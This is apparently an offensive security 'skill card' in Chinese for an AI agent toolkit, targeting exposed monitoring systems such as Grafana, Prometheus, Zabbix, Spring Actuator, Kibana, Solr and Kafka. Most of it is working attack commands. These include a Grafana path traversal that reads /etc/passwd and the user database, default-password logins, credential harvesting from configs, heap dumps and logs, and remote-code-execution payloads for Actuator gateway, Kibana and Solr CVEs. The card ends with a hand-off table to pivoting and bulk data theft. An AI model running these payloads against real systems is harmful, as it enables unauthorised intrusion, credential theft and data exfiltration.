---
name: monitoring-observability
aliases: ["grafana没密码能进", "actuator能把heapdump下来", "3000端口开着面板", "监控面板裸奔", "zabbix页面直接打开"]
description: >-
  监控、日志、可观测性组件裸奔时用这张。触发：3000（Grafana）、9090（Prometheus）、8080/8443（Zabbix）、
  5601（Kibana）、8983（Solr）、9092（Kafka）、8080 上的 `/actuator/`；页面回 `Grafana`、`Prometheus Time Series`、
  `Zabbix`、`Kibana`、`Solr Admin`；`/actuator/env` 或 `/actuator/heapdump` 直接可下。
  产出：全量内网 target 清单 + 从配置/指标/日志里挖出的凭据 + 一条走到执行的路径（四个结论分开写）。
group: nonweb
chain_stage: ② 未认证达面·监控与观测
absorbed:
  - hermes-skills/security/hunt-metrics-exposure（指标端点暴露面）
  - hermes-skills/security/hunt-information-disclosure（配置与堆转储泄露）
version: 1.0.0
---

# 监控与可观测性面（配置与凭据的富矿）

监控组件的定位决定了它的价值：**它必须知道所有被监控对象的口令**。所以一次未授权读，往往等于拿到数据库连接串、云 AK、内部 API token 与整张内网拓扑。这张卡只做三件事：判能不能读、读出来什么、能不能走到执行。

## 一、触发信号

- 端口：3000（Grafana）、9090/9091（Prometheus）、8080/8443 + `/zabbix/`、5601（Kibana）、8983（Solr）、9092/9094（Kafka）、8080 上的 `/actuator/*`
- 页面特征：`Grafana` 登录页、`Prometheus Time Series Collection and Processing Server`、`Zabbix`、`Kibana` 加载壳、`Solr Admin`
- 未授权直接可读：`/api/v1/targets`、`/actuator/env`、`/metrics`、`/api/health`
- 站内其他系统报错里出现 `prometheus`、`grafana`、`zabbix`、`loki`、`skywalking`、`jaeger`
- 你已经拿到一个内网 IP，却不知道这台机器监控着谁——反过来用监控反查全网

## 二、判据（四档）

| 档 | 门槛 |
|---|---|
| `observability-leak` | 读到监控/配置内容，且内容来自目标（不是登录页、不是默认占位数据）。能读到 `/api/v1/targets` 的 target 清单或 `/actuator/env` 的配置键即成立 |
| `cred-leak` | 从读到的内容里抽出**可用凭据**（数据库 DSN、云 AK/SK、JWT secret、内网 API token），并至少只读验证一次成功（`mysql -e "select 1"`、`aws sts get-caller-identity`、用 token 打一个只读接口 200） |
| `unauth-exec` | 走到命令执行或等价控制：Actuator gateway refresh、Zabbix `script.execute`、Solr Velocity、Kibana 原型链，证据是命令回显或 `id` 输出 |
| `false-positive` | 只看到登录页、只拿到 `health`/`info`、读到的是演示数据、或凭据验证 401 |

硬门槛：`cred-leak` 必须带一次"用这条凭据真的读到了东西"的回显；抽到口令但一次都没验证成功，最高记 `observability-leak`。

## 三、命令

```bash
T=<TARGET>; W=$HOME/obs/$T; mkdir -p $W; cd $W
```

### 3.1 Grafana：先读库，再读数据源

```bash
# 版本与未授权面
curl -s "http://$T:3000/api/health" | tee grafana-health.json
curl -s -o /dev/null -w '%{http_code}\n' "http://$T:3000/api/dashboards/home"

# 路径穿越读文件（CVE-2021-43798，8.0.0–8.3.0）
curl -s --path-as-is "http://$T:3000/public/plugins/alertlist/../../../../../../../../etc/passwd" | head -5
curl -s --path-as-is "http://$T:3000/public/plugins/alertlist/../../../../../../../../var/lib/grafana/grafana.db" -o grafana.db
sqlite3 grafana.db "select login,password,salt from user;" 2>/dev/null | head

# 默认口令 + 数据源（数据源里就是数据库口令）
curl -s -u admin:admin "http://$T:3000/api/datasources" | tee ds.json
curl -s -u admin:admin -X POST "http://$T:3000/api/ds/query" \
  -H 'Content-Type: application/json' \
  -d '{"queries":[{"refId":"A","datasource":{"type":"mysql","uid":"<UID>"},"rawSql":"select user(),database()","format":"table"}],"from":"now-1h","to":"now"}'
```
判据：`/api/datasources` 里出现 `url`、`user`、`secureJsonData` 即拿到连接面；`/api/ds/query` 回结果即等于拿到达据库读权限。

### 3.2 Prometheus：一张表就是一张内网地图

```bash
curl -s "http://$T:9090/api/v1/targets?state=active" | tee targets.json
jq -r '.data.activeTargets[].scrapeUrl' targets.json | sort -u | head -50
curl -s "http://$T:9090/api/v1/label/__name__/values" | jq -r '.data[]' | head -30
curl -s "http://$T:9090/api/v1/status/config" | tee prom-config.yaml      # scrape 配置里带 basic_auth / bearer_token
curl -s "http://$T:9090/api/v1/query?query=up" | jq -r '.data.result[].metric.instance' | sort -u
curl -s "http://$T:9090/api/v1/status/flags" | head -40                  # 暴露配置路径与存储路径
```
判据：`targets.json` 里的 `scrapeUrl` 与 `prom-config.yaml` 里的 `basic_auth.password` 是两张最值钱的表——前者是内网资产全表，后者是登录凭据。

### 3.3 Zabbix：API 一把梭到资产与脚本执行

```bash
# 默认 Admin/zabbix（Zabbix 5+ 强制改密，先试再判）
curl -s -X POST "http://$T/api_jsonrpc.php" -H 'Content-Type: application/json-rpc' \
  -d '{"jsonrpc":"2.0","method":"user.login","params":{"user":"Admin","password":"zabbix"},"id":1}' | tee zbx-login.json
TOKEN=$(jq -r '.result' zbx-login.json)

curl -s -X POST "http://$T/api_jsonrpc.php" -H 'Content-Type: application/json-rpc' \
  -d "{\"jsonrpc\":\"2.0\",\"method\":\"host.get\",\"params\":{\"output\":[\"host\",\"name\",\"interfaces\"]},\"auth\":\"$TOKEN\",\"id\":2}" | tee zbx-hosts.json

# 主机上的监控脚本与宏（宏里常有数据库口令）
curl -s -X POST "http://$T/api_jsonrpc.php" -H 'Content-Type: application/json-rpc' \
  -d "{\"jsonrpc\":\"2.0\",\"method\":\"usermacro.get\",\"params\":{\"output\":\"extend\"},\"auth\":\"$TOKEN\",\"id\":3}"
```
判据：`zbx-hosts.json` 里 `interfaces[].ip` 是内网资产；`usermacro.get` 里出现 `{$DB_PASS}` 一类即凭据面。

### 3.4 Spring Boot Actuator：配置与堆转储

```bash
for p in env health info mappings beans configprops threaddump heapdump httptrace loggers gateway/routes jolokia; do
  printf '%-18s %s\n' "$p" "$(curl -s -o /dev/null -w '%{http_code}' http://$T:8080/actuator/$p)"
done

curl -s "http://$T:8080/actuator/env" | jq -r '.. | .value? // empty' | grep -Ei 'pass|secret|key|token' | head -20
curl -s "http://$T:8080/actuator/configprops" | grep -Ei 'password|secret' | head
curl -s "http://$T:8080/actuator/heapdump" -o heap.hprof && strings heap.hprof | grep -Ei 'jdbc:|password=|secret' | head -20
curl -s "http://$T:8080/actuator/httptrace" | jq -r '.. | .headers? // empty' | grep -i authorization | head

# Gateway 路由注入（CVE-2022-22947）
curl -s -X POST "http://$T:8080/actuator/gateway/routes/x" -H 'Content-Type: application/json' \
  -d '{"id":"x","filters":[{"name":"AddResponseHeader","args":{"name":"X","value":"#{new String(T(java.util.Base64).getDecoder().decode(\"<B64_CMD>\"))}"}}],"uri":"http://example.com","predicates":[{"name":"Path","args":{"_genkey_0":"/x"}}]}'
curl -s -X POST "http://$T:8080/actuator/gateway/refresh"
curl -s -i "http://$T:8080/x" | grep -i '^X:'
```
判据：`env` 里出现明文口令即 `cred-leak`；`heapdump` + `strings` 出的 `jdbc:mysql://user:pass@` 是最常见的库口令来源；`refresh` 后响应头回显命令输出即 `unauth-exec`。

### 3.5 Kibana / Solr / Kafka

```bash
# Kibana 版本与未授权数据
curl -s "http://$T:5601/api/status" | jq -r '.version.number'
curl -s "http://$T:5601/app/kibana#/discover" -o /dev/null -w '%{http_code}\n'
curl -s "http://$T:5601/api/saved_objects/_find?type=index-pattern" | head -c 400
# CVE-2019-7609（Kibana < 6.6.1 原型链）
curl -s -X POST "http://$T:5601/api/timelion/run" -H 'Content-Type: application/json' \
  -d '{"sheet":[".es(*).props(label.__proto__.env.AAAA=\"require('"'"'child_process'"'"').exec('"'"'id'"'"')\")"].join("\n")}'

# Solr Admin 与 Velocity RCE（CVE-2019-17558）
curl -s "http://$T:8983/solr/admin/cores?wt=json" | jq -r '.status | keys[]'
curl -s -X POST "http://$T:8983/solr/<CORE>/config" -H 'Content-Type: application/json' \
  -d '{"update-queryresponsewriter":{"startup":"velocity","name":"velocity","class":"solr.VelocityResponseWriter","template.base.dir":"","solr.resource.loader.enabled":"true","params.resource.loader.enabled":"true"}}'
curl -s "http://$T:8983/solr/<CORE>/select?q=1&&wt=velocity&v.template=custom&v.template.custom=%23set(%24x%3D%24xxx.getClass().forName(%22java.lang.Runtime%22).getMethod(%22getRuntime%22%2Cnull).invoke(null%2Cnull).exec(%22id%22))%24x"

# Kafka 未授权（9092）
python3 - <<'PY'
from kafka import KafkaConsumer
c = KafkaConsumer(bootstrap_servers='<TARGET>:9092', consumer_timeout_ms=4000, auto_offset_reset='earliest')
print([t for t in c.topics()][:40])
PY
```
判据：Kibana/Solr 的 `unauth-exec` 必须有命令回显；Kafka 只要能 `topics()` 就能往下消费业务消息（消息里常带手机号、订单号与内部 token）。

### 3.6 从指标与日志里挖凭据（这一步最常被漏）

```bash
# 日志平台（Loki / ES / Kibana）里搜凭据关键字
curl -s "http://$T:9200/_search?q=password&size=20" | jq -r '.hits.hits[]._source' | head -40
curl -s "http://$T:3100/loki/api/v1/query_range?query=%7Bjob%3D~%22.%2B%22%7D%20%7C~%20%22password%22&limit=50" | head -c 600
# 指标里带 URL（user:pass@host 形态）
curl -s "http://$T:9090/api/v1/query?query=%7B__name__%3D~%22.%2A%22%7D" | grep -Eo 'https?://[^" ]+:[^" ]+@[^" ]+' | head
```
判据：出现 `jdbc:`、`redis://:pass@`、`https://user:pass@`、`Authorization: Bearer` 一类即 `cred-leak`，抽出来立刻只读验证。

## 四、升级路径

| 拿到 | 下一步 | 交给 |
|---|---|---|
| 内网 target 清单 | 按段铺面、判可达 | `postexp/internal-pivot-scan` / `recon/port-service-fingerprint` |
| 数据库 DSN | 直连取数、判能否写文件 | `nonweb/unauth-database` → `lpe/db-privesc` |
| 云 AK/SK | 判身份与提权 | `nonweb/cloud-iam-privesc` |
| 内部 API token | 打业务接口取数 | `authz/idor-bola` / `biz/api-bulk-dump` |
| Actuator/Zabbix/Solr 执行 | 变稳定通道 | `postexp/rce-landing` |
| 备份路径 | 取全量备份 | `nonweb/backup-and-fileserver` |

## 五、常见假阴性（最容易判成"没东西"）

1. **Actuator 只开了 `health`/`info`**：仍要试 `mappings`（拿全量路由）与 `loggers`（改日志级别配合盲打）。
2. **`heapdump` 被禁但 `env` 可用**：两个端点权限配置不同，别因为一个 404 就撤。
3. **Grafana 版本对但插件目录不存在**：换 `public/plugins/grafana-version-history` 等其他内置插件试路径穿越。
4. **Zabbix API 需要 token 而默认口令失败**：先试 `user.checkAuthentication` 与匿名 `apiinfo.version`（它不需要认证）。
5. **Prometheus 只允许 GET 且限了 `/api/v1/targets`**：改试 `/api/v1/status/config` 与 `/flags`，有的部署只封了一个路径。
6. **Kibana 是 8.x**：原型链 CVE 不适用，但 `/api/saved_objects` 未授权仍可能读 index-pattern 与 dashboard，里面有索引名与字段名。

## 六、清理与留痕

- 读到的 `grafana.db`、`heap.hprof`、`prom-config.yaml` 一律进 `<W>`，文件名带目标 IP 与时间；口令写进凭据库时同时记"从哪个端点读到的"。
- 不要改监控配置：改 scrape 目标、删 datasource、改告警会触发运维与审计。**只读**是这张卡的原则，唯一的例外是 Actuator gateway 路由（用完立刻 DELETE 并 refresh 还原）。
- Actuator 注入的路由必须删：`curl -X DELETE "http://$T:8080/actuator/gateway/routes/x"` + `refresh`，并在报告里写明已还原。
- Zabbix 若用了 API 写操作（建脚本、执行命令），记下 objectid 并删除。

## 七、与相邻卡的分工

- `nonweb/unauth-middleware`：管 Redis/Mongo/ES/Memcached/Docker API 这些**数据面中间件**；本卡管**观测面**（它们监控别人，口令密度更高）。
- `authz/admin-console-postauth`：管业务后台的六件事；本卡管运维后台。
- `nonweb/bastion-jumpserver`：堡垒机是"人的入口"，本卡是"系统的眼睛"，两者常常同段相邻，先打能读的那个。
- `postexp/rce-landing`：本卡给出执行点后立刻交接，不要在监控机上停留。
